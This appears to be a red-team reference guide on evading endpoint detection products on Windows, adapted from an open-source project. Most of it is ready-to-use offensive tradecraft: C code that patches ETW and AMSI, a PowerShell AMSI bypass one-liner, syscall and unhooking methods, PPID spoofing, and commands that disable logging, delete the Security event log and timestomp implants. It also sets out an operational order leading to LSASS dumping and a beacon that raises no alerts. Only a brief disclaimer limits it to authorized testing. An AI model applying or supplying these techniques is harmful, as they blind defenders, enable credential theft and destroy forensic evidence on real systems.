# EDR Evasion — From Defensive Implementation RE to Red Team Bypass

Goal: reverse engineer the EDR/AV's hook table, ETW providers, and AMSI implementation, then write targeted unhook / indirect syscall / ETW patch / call stack spoof to bypass detection. Aligned with MITRE ATT&CK T1562 (Impair Defenses).

**Authorized red team / adversarial simulation / own-product testing only.** See `references/ethics-roe.md` for the full ROE.

## The Four Monitoring Surfaces

```
EDR Monitoring Surface           Red Team Countermeasure
─────────────────────────       ──────────────────────────
User-mode ntdll hooks   ◄──►   unhook (Peruns Fart / fresh ntdll from disk)
                                  indirect syscall (Hells Gate / Halos Gate / Tartarus)
                                  hardware breakpoint Blindside

Kernel callbacks        ◄──►   call stack spoof (CallStackSpoofer / SilentMoonwalk)
(Ps/Cm/Ob families)                chain through legitimate trigger paths

ETW telemetry          ◄──►   EtwEventWrite head patch
(Microsoft-Windows-Threat-         NtTraceControl to stop provider
 Intelligence etc.)                AmsiContext corruption

AMSI scan              ◄──►   AmsiScanBuffer patch (mov eax, 0x80070057; ret)
(amsi.dll)                         hardware breakpoint bypass
                                  reflective load a clean amsi.dll copy
```

Key insights:

- **EDRs are not black boxes** — every hook / callback / provider is RE-able with IDA + WinDbg.
- **Bypasses must be combined** — a single unhook won't stop ETW alerts; an AMSI patch alone won't bypass syscall hooks.
- **Order of operations matters** — patch ETW first, then AMSI, then unhook. Wrong order = EDR gets the unhook alert before ETW is blinded.
- **Modern EDRs use ETW + kernel callbacks as primary surfaces** — pure user-mode unhooking is no longer sufficient.

## EDR Fingerprinting

```powershell
# List common EDR/AV drivers
Get-Service | Where-Object {$_.Name -match 'CSAgent|SentinelAgent|elasticendpoint|esets|ekrn|MsMpEng|wdsvc|cyserver|sysmon|aswbidsagent'}

# List loaded minifilters
fltmc filters
```

### Common EDR Fingerprints

| Vendor / Product | User-mode components | Kernel driver | Primary monitoring surfaces |
|---|---|---|---|
| CrowdStrike Falcon | `CSFalconService.exe`, `CSAgent.sys` injected | `CSAgent.sys`, `CSBoot.sys` | Heavy kernel callbacks + ETW-TI |
| Microsoft Defender for Endpoint | `MsMpEng.exe`, `MpClient.dll` | `WdFilter.sys`, `WdBoot.sys`, `WdNisDrv.sys` | AMSI + ETW-TI + ntdll inline hooks + kernel callbacks |
| SentinelOne | `SentinelAgent.exe`, `SentinelHelperService.exe` | `SentinelMonitor.sys` | Heavy ntdll user-mode hooks + kernel callbacks + own ETW provider |
| Elastic Defend | `elastic-endpoint.exe` | `elastic-endpoint-driver.sys` | Mostly ETW + light ntdll hooks |
| ESET | `ekrn.exe`, `eamsi.dll` | `eamonm.sys`, `epfwwfp.sys` | Heavy user-mode hooks |
| Sophos Intercept X | `SophosFileScanner.exe`, `SophosNtpService.exe` | `SophosED.sys`, `hmpalert.sys` | ntdll hooks + HMPA + kernel callbacks |
| Kaspersky | `avp.exe`, `klif.sys` | `klif.sys`, `klhk.sys` | Heavy user-mode hooks + KLIF minifilter |
| Trend Micro Apex One | `TmListen.exe`, `TmCCSF.dll` | `tmcomm.sys`, `tmactmon.sys` | User-mode hooks + behavior monitoring driver |
| Carbon Black | `RepMgr.exe`, `RepWAV.exe` | `ParityDriver.sys` | Mostly kernel callbacks + ETW |

### Quick Fingerprinting Script

```powershell
$edrSigs = @{
    'CSAgent'           = 'CrowdStrike Falcon'
    'SentinelAgent'     = 'SentinelOne'
    'elastic-endpoint'  = 'Elastic Defend'
    'ekrn'              = 'ESET'
    'MsMpEng'           = 'Microsoft Defender'
    'SophosFileScanner' = 'Sophos Intercept X'
    'avp'               = 'Kaspersky'
    'TmListen'          = 'Trend Micro Apex One'
    'cb'                = 'Carbon Black'
}

Get-Process | ForEach-Object {
    foreach ($k in $edrSigs.Keys) {
        if ($_.ProcessName -match $k) {
            "[+] $($edrSigs[$k]) detected: $($_.ProcessName) (PID $($_.Id))"
        }
    }
}
```

## Extracting the Hook Table

### Method A — Manual ntdll diff (WinDbg + IDA)

1. Attach WinDbg to any process the EDR has injected into.
2. Dump the live `ntdll.dll` `.text` section: `.writemem c:\temp\ntdll_live.bin ntdll+0x0 L?<size>`
3. Copy a clean ntdll from disk: `copy C:\Windows\System32\ntdll.dll C:\temp\ntdll_clean.dll`
4. Load both in IDA, jump to a `Nt*` function. Clean: `mov r10, rcx; mov eax, <SSN>; ... syscall; ret`.
5. If live version starts with `jmp <address>` instead, that's the EDR's hook trampoline.
6. Follow the trampoline — it lands in an EDR DLL. That identifies what to reverse.

### Method B — pe-sieve (automated)

```powershell
pe-sieve64.exe /pid 1234 /shellc 3 /modules 3 /imp 3 /data 3 /dir hooks_dump
```

pe-sieve outputs `*.tag` files listing every modified module and hook address. Feed back to IDA at the RVA for follow-up analysis.

### Method C — API Monitor v2 (dynamic observation)

In a lab environment, use API Monitor v2 to watch which APIs the EDR intercepts:

1. Start API Monitor v2 as admin.
2. API Filter → check "NT Native API → Memory Management", "NT Native API → Process and Thread", and any "Windows Defender / AMSI" categories.
3. Monitor New Process → select test sample.
4. Observe which Nt* calls are mediated by an EDR DLL.
5. Modules tab → see which EDR DLLs are loaded.

### Common EDR DLLs (User-Mode)

| DLL | Vendor | Notes |
|---|---|---|
| `umppc*.dll` | Microsoft Defender | MpClient userland |
| `mpoav.dll` | Microsoft Defender | AMSI provider |
| `aswAMSI.dll` | Avast | AMSI provider |
| `eamsi.dll` | ESET | AMSI provider |
| `IDPMServiceClient.dll` | Sophos | HMPA injection |
| `klsihk64.dll` | Kaspersky | Injected into target processes |
| `CrowdStrike.Sensor.dll` | CrowdStrike | Older versions; modern relies on kernel |
| `SentinelInjection64.dll` | SentinelOne | User-mode injection |
| `TmUmEvt64.dll` | Trend Micro | Behavior monitoring |

## User-Mode ntdll Hook Targets (Most Common)

| Function | Behavior monitored | ATT&CK |
|---|---|---|
| `NtCreateThreadEx` | Remote thread injection, QueueUserAPC | T1055.002 / T1055.004 |
| `NtAllocateVirtualMemory` | shellcode RWX allocation | T1055 |
| `NtAllocateVirtualMemoryEx` | Cross-process allocation (Win10+) | T1055 |
| `NtProtectVirtualMemory` | RW → RX page permission flip | T1055 |
| `NtWriteVirtualMemory` | Cross-process shellcode write | T1055.012 |
| `NtMapViewOfSection` | section-based injection | T1055.013 |
| `NtCreateSection` | paired with MapViewOfSection | T1055.013 |
| `NtOpenProcess` | handle acquisition | T1057 |
| `NtQueueApcThread` / `NtQueueApcThreadEx` | APC injection | T1055.004 |
| `NtCreateProcess` / `NtCreateProcessEx` / `NtCreateUserProcess` | child process creation (incl. PPID spoof) | T1106 |
| `NtSetContextThread` | thread context hijack injection | T1055.003 |
| `NtResumeThread` | thread resume after injection | T1055 |
| `NtQuerySystemInformation` | process / driver / handle enumeration | T1057 / T1082 |
| `NtAdjustPrivilegesToken` | privilege escalation (SeDebugPrivilege) | T1134 |
| `NtLoadDriver` | kernel driver load (BYOVD) | T1543.003 |

## Kernel Callbacks

| API | When fires | Defensive use |
|---|---|---|
| `PsSetCreateProcessNotifyRoutineEx` | Process create / exit | Block suspicious child processes |
| `PsSetCreateThreadNotifyRoutine` | Thread create / exit | Detect remote thread injection |
| `PsSetLoadImageNotifyRoutine` | DLL / EXE load | Module integrity / unsigned blocking |
| `CmRegisterCallback` / `CmRegisterCallbackEx` | Registry operations | Persistence detection |
| `ObRegisterCallbacks` | `OpenProcess` / `OpenThread` handle requests | Prevent LSASS handle acquisition (T1003.001) |
| `MmRegisterPhysicalMemoryCallback` | Physical memory mapping | Anti-DMA / memory forensics |
| `IoRegisterFsRegistrationChange` | File system registration | Minifilter coordination |
| `KeRegisterNmiCallback` | NMI (rare) | Anomaly monitoring |
| `EtwRegister` (kernel side) | Kernel ETW reporting | Symbiotic with ETW-TI |

### Enumerate Registered Callbacks (WinDbg + kernel debug)

```
0: kd> dx -r1 nt!PspCreateProcessNotifyRoutine
0: kd> dx -r1 nt!PspCreateThreadNotifyRoutine
0: kd> dx -r1 nt!PspLoadImageNotifyRoutine
0: kd> !object \Callback
0: kd> !object \Callback\ProcessObject
```

Or use PChunter / DRVHV for visual inspection without kernel debugging.

## Bypass Techniques

### 1. Peruns Fart / Fresh ntdll from Disk

**Principle:** EDR hooks live in the current process's memory copy of `ntdll.dll`. The on-disk `C:\Windows\System32\ntdll.dll` is clean. Re-map the disk version and overwrite the in-memory `.text` section — hooks erased.

```c
// 1. CreateFileW("\\Device\\HarddiskVolumeX\\Windows\\System32\\ntdll.dll")  // raw path to bypass monitoring
// 2. NtCreateSection (SEC_IMAGE)
// 3. NtMapViewOfSection to a new address
// 4. Find the .text section in the new mapping
// 5. NtProtectVirtualMemory to make the current ntdll .text RW
// 6. memcpy overwrite
// 7. NtProtectVirtualMemory restore to RX
```

**Caveats:**
- `NtProtectVirtualMemory` itself is likely hooked — use direct syscall to invoke it.
- Modern EDRs monitor `NtProtectVirtualMemory` writes targeting ntdll memory — pair with ETW patch first.
- Peruns Fart leaves ETW-TI events `KERNEL_MODULE_LOAD`, `PROTECTVM` — patch ETW first.

### 2. Direct Syscall

**Principle:** Skip ntdll's exported functions entirely; write your own syscall stub:

```asm
NtAllocateVirtualMemory:
    mov r10, rcx
    mov eax, 0x18      ; SSN (varies per version)
    syscall
    ret
```

`syscall` jumps directly from user mode to the kernel SSDT, bypassing all user-mode hooks.

**SysWhispers3:**

```powershell
git clone https://github.com/klezVirus/SysWhispers3
cd SysWhispers3
python3 syswhispers.py --preset all --action edit -o syscalls
```

Produces `syscalls.h`, `syscalls.c`, `syscalls.asm`. Add .asm to Visual Studio project, enable MASM, replace `Nt*` calls with `Sw3Nt*`.

**Drawback:** `syscall` instruction lives in implant's own `.text` (not inside ntdll). Kernel-mode telemetry sees "syscall from non-ntdll address" — which is why indirect syscall was invented.

### 3. Indirect Syscall (Jumper Mode)

**Principle:** `syscall` instruction still executes from ntdll (legitimate address), but we control SSN and return address:

```
implant code:
    mov r10, rcx
    mov eax, <SSN>
    jmp [<address of a syscall;ret gadget inside ntdll>]   ; syscall is in ntdll, not in implant
```

Gadget is typically the `syscall; ret` two-byte sequence at the end of any `Nt*` function. Kernel-mode ETW providers see RIP as a ntdll address — consistent with legitimate behavior.

**SysWhispers3 indirect mode:**

```powershell
python3 syswhispers.py --preset all --action edit --mode jumper -o syscalls
# --mode jumper            => indirect syscall
# --mode jumper_randomized => randomized jmp targets to reduce signature
```

### 4. Hells Gate / Halos Gate / Tartarus Gate

These solve "dynamic SSN resolution":

- **Hells Gate:** Assumes ntdll is not hooked. Walks `Nt*` exports at implant startup, extracts SSN from first 4 bytes (`mov eax, <SSN>`). Pro: cross-version portable. Con: fails if ntdll is hooked (first byte changed to `jmp`).
- **Halos Gate:** Fixes Hells Gate's hook problem. If a function appears hooked, scan ±N neighboring functions. Since `Nt*` SSNs are consecutive integers, derive the hooked function's SSN from neighbors.
- **Tartarus Gate:** Handles advanced hooks that change the SSN but keep the `syscall` instruction. Also validates the SSN and `syscall;ret` gadget address together. Most stable.

**Reference implementations:**

- Hells Gate: `am0nsec/HellsGate`
- Halos Gate: `am0nsec/HellsGate` / `SafeBreach-Labs/HalosGate-PoC`
- Tartarus Gate: `trickster0/TartarusGate`
- SysWhispers3: integrates all three

### 5. Hardware Breakpoint Blindside

**Principle:** Use debug registers `DR0-DR3` to set a hardware breakpoint at the EDR hook trampoline entry. A VEH (Vectored Exception Handler) catches the breakpoint and redirects RIP directly past the hook trampoline, landing on the legitimate `syscall;ret` portion of ntdll.

**Advantages:**
- No need to write ntdll memory (no `NtProtectVirtualMemory` alert).
- No need to unhook (hook still there, just bypassed).
- ETW-TI sees no memory modification.

```c
// 1. AddVectoredExceptionHandler
// 2. Set DR0..DR3 on each hooked function entry (max 4, use single-step rotate for more)
// 3. SetThreadContext(thread, &ctx) to write DRx
// 4. When EDR hook trampoline triggers the hardware breakpoint -> VEH takes over
// 5. VEH changes EXCEPTION_POINTERS->ContextRecord->Rip to ntdll's legitimate syscall;ret
// 6. ContinueExecution

LONG CALLBACK Blindside(EXCEPTION_POINTERS* ep) {
    if (ep->ExceptionRecord->ExceptionCode == EXCEPTION_SINGLE_STEP) {
        DWORD64 rip = ep->ContextRecord->Rip;
        if (rip == g_hookedNtAllocVM) {
            // SSN already in eax; R10 = RCX; jump to ntdll's syscall;ret
            ep->ContextRecord->Rip = (DWORD64)g_syscallGadget;
            return EXCEPTION_CONTINUE_EXECUTION;
        }
    }
    return EXCEPTION_CONTINUE_SEARCH;
}
```

**Limitations:**
- Each thread has its own DRx — multi-threaded code needs separate setup.
- Some EDRs hook `NtSetContextThread` / `NtGetContextThread` — bypass those first.
- Win11 22H2+ HVCI / anti-debug mitigations may interfere.

### 6. Call Stack Spoofing

**Problem:** Modern EDRs call `RtlCaptureStackBackTrace` inside the kernel entry of `NtAllocateVirtualMemory` / `NtCreateThreadEx` and report the full call stack. Implant stacks contain non-image-backed memory frames → high-confidence alert.

**Approach A — CallStackSpoofer (WithSecureLabs):**
1. Before the syscall, swap the current thread's stack to a faked legitimate stack.
2. Fake stack frames look like `kernel32!BaseThreadInitThunk → ntdll!RtlUserThreadStart` — fully legitimate.
3. After syscall returns, swap back to the real stack.

**Approach B — SilentMoonwalk (more aggressive):**
Uses a desynchronized stack: a custom trampoline modifies RSP / RBP / stack contents before the syscall. `RtlCaptureStackBackTrace` sees the fake stack. `RtlVirtualUnwind` walks into the fake `RUNTIME_FUNCTION` / `UNWIND_INFO` chain.

**Operational OPSEC:** call stack spoof + indirect syscall + ETW patch is currently the most stable combo against CrowdStrike and SentinelOne. The sleep phase also needs spoofing — spoofing only at execution time is insufficient (EDRs sample periodically).

## ETW Patching

### Key ETW Providers (red team cares about)

| Provider GUID | Name | Used by |
|---|---|---|
| `{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}` | Microsoft-Windows-Threat-Intelligence (ETW-TI) | Defender, MDE, third-party EDRs |
| `{A0C1853B-5C40-4B15-8766-3CF1C58F985A}` | Microsoft-Antimalware-Scan-Interface | Defender AMSI reports |
| `{22FB2CD6-0E7B-422B-A0C7-2FAD1FD0E716}` | Microsoft-Windows-Kernel-Process | Process / thread base events |
| `{2839FF94-8F12-4E1B-82E3-AF7AF77A450F}` | Microsoft-Windows-DotNETRuntime | .NET load, JIT |
| `{E13C0D23-CCBC-4E12-931B-D9CC2EEE27E4}` | .NET CLR | CLR startup |

### Method A — EtwEventWrite Head Patch

Replace `ntdll!EtwEventWrite`'s prologue with immediate success return:

```
Original:
  4C 8B DC                 mov r11, rsp
  48 81 EC 88 00 00 00     sub rsp, 88h
  ...

Patched (x64):
  33 C0                    xor eax, eax       ; STATUS_SUCCESS = 0
  C3                       ret
```

C implementation:

```c
#include <windows.h>

BOOL PatchEtwEventWrite(void) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return FALSE;
    FARPROC pEtw = GetProcAddress(hNtdll, "EtwEventWrite");
    if (!pEtw) return FALSE;

    BYTE patch[] = { 0x33, 0xC0, 0xC3 };   // xor eax,eax; ret
    DWORD oldProt = 0;

    // Note: VirtualProtect itself may be hooked -> use indirect syscall version
    if (!VirtualProtect(pEtw, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt))
        return FALSE;
    memcpy(pEtw, patch, sizeof(patch));
    VirtualProtect(pEtw, sizeof(patch), oldProt, &oldProt);
    return TRUE;
}
```

**OPSEC warning:** Writing to ntdll memory is itself an ETW-TI-monitored `ALPC_MODIFY_PROCESS` / `PROTECTVM` event source. MUST use indirect syscall to bypass `NtProtectVirtualMemory` hook BEFORE patching.

### Method B — EtwEventEnabled Always-False

Don't modify `EtwEventWrite`; make `EtwEventEnabled` always return FALSE. Application code checks "is provider enabled?" first and skips `EtwEventWrite` if false. Friendlier to memory-hash integrity checks.

```c
BYTE patch[] = { 0x32, 0xC0, 0xC3 };   // xor al,al; ret
```

### Method C — NtTraceControl Stop Provider

Use syscall to directly stop the EDR's trace session (invasive but doesn't modify ntdll bytes):

```c
// NtTraceControl(EtwpStopTrace, ...)
// Requires SeSystemProfilePrivilege or higher
// Suitable after Local Admin + UAC bypass
```

Less common in practice because stopping the session triggers an "ETW provider stopped" event on another pipe, and requires high privileges.

### Method D — Kernel-Mode ETW Patch (BYOVD Only)

```
nt!EtwpEventTracingProviderEnableInfo
nt!EtwThreatIntProvRegHandle
```

Directly zero these to discard all ETW-TI events. Belongs to the `attack-chain` BYOVD phase — outside this reference's scope.

## AMSI Bypass

### Classic AmsiScanBuffer Patch

```c
// amsi.dll!AmsiScanBuffer entry write:
//   mov eax, 0x80070057     ; E_INVALIDARG
//   ret

BOOL PatchAmsi(void) {
    HMODULE h = LoadLibraryA("amsi.dll");
    if (!h) return FALSE;
    FARPROC p = GetProcAddress(h, "AmsiScanBuffer");
    if (!p) return FALSE;

    BYTE patch64[] = {
        0xB8, 0x57, 0x00, 0x07, 0x80,   // mov eax, 0x80070057
        0xC3                              // ret
    };
    DWORD old = 0;
    VirtualProtect(p, sizeof(patch64), PAGE_EXECUTE_READWRITE, &old);
    memcpy(p, patch64, sizeof(patch64));
    VirtualProtect(p, sizeof(patch64), old, &old);
    return TRUE;
}
```

PowerShell one-liner (concept only; signature will be caught by Defender in real environments):

```powershell
[Ref].Assembly.GetType('System.Management.Automation.'+$([char]65+'msi'+'Utils')).GetField($([char]97+'msiInitFailed'),'NonPublic,Static').SetValue($null,$true)
```

### Advanced 1 — Hardware Breakpoint AMSI Bypass

Don't touch amsi.dll memory (avoids integrity scans):

1. `AddVectoredExceptionHandler`
2. Set `DR0` at the `AmsiScanBuffer` entry.
3. When VEH hits: set `RAX = 0x80070057`, set `RIP = address of a ret instruction`, `RSP += 8`.
4. `ContinueExecution`.

Shares VEH infrastructure with HWBP Blindside.

### Advanced 2 — AmsiContext / AmsiSession Corruption

Construct a malformed `AmsiContext` so `AmsiScanBuffer` fails internal validation and returns success + `AMSI_RESULT_CLEAN`:

```
// AmsiContext header should be "AMSI" magic
// Change to "XXXX" -> AmsiScanBuffer validation fails but returns S_OK + AMSI_RESULT_CLEAN
```

### Advanced 3 — Reflective Load a Clean amsi.dll Copy

Don't use the system amsi.dll; reflectively load a clean copy into your process and redirect the PowerShell engine's AMSI calls to it. Useful against EDRs that intercept `PowerShell.exe` startup at the load phase.

## Anti-Forensics — Clearing Traces

### Disable PowerShell ScriptBlock Logging

```powershell
# Registry (requires admin)
Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging' `
    -Name 'EnableScriptBlockLogging' -Value 0 -Force

Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging' `
    -Name 'EnableModuleLogging' -Value 0 -Force

Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription' `
    -Name 'EnableTranscripting' -Value 0 -Force
```

### Clear PowerShell History

```powershell
Clear-History
Remove-Item (Get-PSReadLineOption).HistorySavePath -Force -ErrorAction SilentlyContinue
```

### Clear Prefetch (requires SYSTEM)

```powershell
Remove-Item 'C:\Windows\Prefetch\implant*.pf' -Force
# Full clear (drastic, use with caution):
# Remove-Item 'C:\Windows\Prefetch\*.pf' -Force
```

### Clear ETL Logs

```powershell
logman stop "EventLog-Security" -ets
Remove-Item 'C:\Windows\System32\winevt\Logs\Security.evtx' -Force -ErrorAction SilentlyContinue
# Note: directly deleting .evtx will cause Event Log Service to recreate and write a "log cleared" event (Event ID 1102).
# More subtle: in-memory patch wevtsvc.dll's EventLog API (T1070.001)
```

### Timestamp Spoofing (T1070.006)

```powershell
$f = 'C:\Windows\Temp\implant.dll'
$ref = 'C:\Windows\System32\notepad.exe'
(Get-Item $f).CreationTime   = (Get-Item $ref).CreationTime
(Get-Item $f).LastWriteTime  = (Get-Item $ref).LastWriteTime
(Get-Item $f).LastAccessTime = (Get-Item $ref).LastAccessTime
```

## Sysmon Evasion

| Event ID | Meaning |
|---|---|
| 1 | ProcessCreate (incl. PPID, CommandLine, Hash) |
| 7 | ImageLoad (DLL load) |
| 8 | CreateRemoteThread |
| 10 | ProcessAccess (OpenProcess) |
| 11 | FileCreate |
| 12/13/14 | Registry |
| 22 | DNS Query |
| 25 | ProcessTampering (image hollowing) |

### Evasion Strategies

1. **Don't spawn new processes** — operate entirely within an injected process to avoid Event ID 1.
2. **PPID Spoof** — use `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS)` to set PPID to `explorer.exe`:

```c
STARTUPINFOEX si = {0};
PROCESS_INFORMATION pi = {0};
SIZE_T size = 0;
HANDLE hParent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, g_explorerPid);

si.StartupInfo.cb = sizeof(STARTUPINFOEX);
InitializeProcThreadAttributeList(NULL, 1, 0, &size);
si.lpAttributeList = (LPPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, size);
InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &size);
UpdateProcThreadAttribute(si.lpAttributeList, 0,
    PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, &hParent, sizeof(HANDLE), NULL, NULL);

CreateProcessW(L"C:\\Windows\\System32\\notepad.exe", NULL, NULL, NULL, FALSE,
    EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi);
```

3. **Unbacked memory + don't touch images** — Process Hollowing is caught by Sysmon Event ID 25. Prefer **module stomping** or **dirty vanity**.
4. **No remote threads** — avoid Event ID 8; use `NtCreateThreadEx` in own process / APC / Early Bird APC.
5. **DNS over HTTPS** — avoid Event ID 22.

## Operational Order of Operations

**Wrong order = EDR gets the alert first, all subsequent actions are blocked.**

Correct sequence:

```
1. AMSI bypass (HWBP preferred to avoid writing amsi.dll)
   ─── Allows .NET / PowerShell to load the implant without scanning
2. ETW patch (patch EtwEventWrite before any syscall)
   ─── Blinds telemetry for all subsequent actions
3. NtProtectVirtualMemory via indirect syscall
   ─── Establish a "safe" memory permission change channel
4. Unhook ntdll (Peruns Fart) or enable indirect syscall
   ─── Erase user-mode hooks
5. Call stack spoof setup
   ─── Prepare the fake stack for all subsequent syscalls
6. Actual payload execution (injection / lateral / LSASS dump)
7. Trace clearing (PowerShell history / Prefetch / timestamps)
```

Wrong order examples:

```
❌ Unhook ntdll first → ETW-TI immediately reports PROTECTVM + module modification → SOC gets the alert
❌ Dump LSASS first → AMSI / ETW not yet suppressed → high-confidence T1003.001 alert
✅ AMSI → ETW → unhook → spoof → payload
```

## Technique Selection Matrix

| Technique | Defeats | Complexity | Current Effectiveness | ATT&CK |
|---|---|---|---|---|
| Peruns Fart | User-mode hooks | Low | Medium (ETW catches easily) | T1562.001 |
| Direct syscall (SysWhispers) | User-mode hooks | Low | Low-Medium (kernel sees RIP in implant) | T1106 / T1562.001 |
| Indirect syscall (jumper) | User-mode hooks + kernel RIP detection | Medium | Medium-High | T1106 |
| Hells Gate / Halos Gate / Tartarus | SSN resolution | Medium | High (infrastructure) | T1027 |
| HWBP Blindside | Hooks + no memory write | High | High | T1562.001 |
| CallStackSpoofer / SilentMoonwalk | Call stack telemetry | High | High | T1564 |

**Recommended combo for current CrowdStrike / SentinelOne:** Halos Gate + indirect syscall + CallStackSpoofer + ETW patch.

## Typical Scenarios

### Scenario 1: Cobalt-Strike-like Beacon past Defender + Sysmon

```
Target: Windows 11 Enterprise + Defender (cloud scanning on) + Sysmon (olaf config)
Requirement: beacon lands, callbacks, no alerts

Combo:
  1. Shellcode encrypted at rest, decrypt at runtime
  2. AMSI patch (if delivered via PowerShell)
  3. EtwEventWrite patch (kill ETW-TI)
  4. Indirect syscall + Halos Gate (kill ntdll hook alerts)
  5. PPID spoof to explorer.exe
  6. Sleep phase uses Ekko / Foliage to encrypt own memory
```

### Scenario 2: EDR Sleep Mask on an Existing Low-Priv Shell

```
Precondition: phished medium-IL shell, EDR monitoring
Risk: long dwell time → memory scan finds beacon

Solution:
  1. No new RWX memory allocations
  2. Sleep uses Ekko:
       WaitForSingleObjectEx + CreateTimerQueueTimer
       Timer encrypts own .text + zeroes the stack
  3. Wake uses ROP to restore
  4. Pair with call stack spoof so RtlCaptureStackBackTrace doesn't see beacon addresses
```

## References

- pe-sieve: https://github.com/hasherezade/pe-sieve
- HollowsHunter: https://github.com/hasherezade/hollows_hunter
- API Monitor v2: http://www.rohitab.com/apimonitor
- SysWhispers3: https://github.com/klezVirus/SysWhispers3
- Hells Gate / Halos Gate PoC: https://github.com/am0nsec/HellsGate, https://github.com/SafeBreach-Labs/HalosGate-PoC
- Tartarus Gate: https://github.com/trickster0/TartarusGate
- CallStackSpoofer: https://github.com/WithSecureLabs/CallStackSpoofer
- SilentMoonwalk: https://github.com/klezVirus/SilentMoonwalk
- Blindside (hardware breakpoint): https://www.cyberark.com/resources/threat-research-blog/blindside-a-new-technique-for-edr-evasion-with-hardware-breakpoints
- AMSI Bypass collection: https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell
- Sysmon olaf config: https://github.com/olafhartong/sysmon-modular
- Ekko sleep mask: https://github.com/Cracked5pider/Ekko
- Foliage sleep obfuscation: https://github.com/SecIdiot/FOLIAGE
- ETW Patching overview: https://www.mdsec.co.uk/2020/03/hiding-your-net-etw/
- MITRE ATT&CK T1562: https://attack.mitre.org/techniques/T1562/
- MITRE ATT&CK T1055: https://attack.mitre.org/techniques/T1055/

## Attribution

Content adapted from the `edr-bypass-re` module of the [zhaoxuya520/reverse-skill](https://github.com/zhaoxuya520/reverse-skill) project (MIT license). The original is bilingual (Chinese + English). This reference is an English adaptation with the same technical content. See `references/external-resources.md` for the full module index of the upstream project.
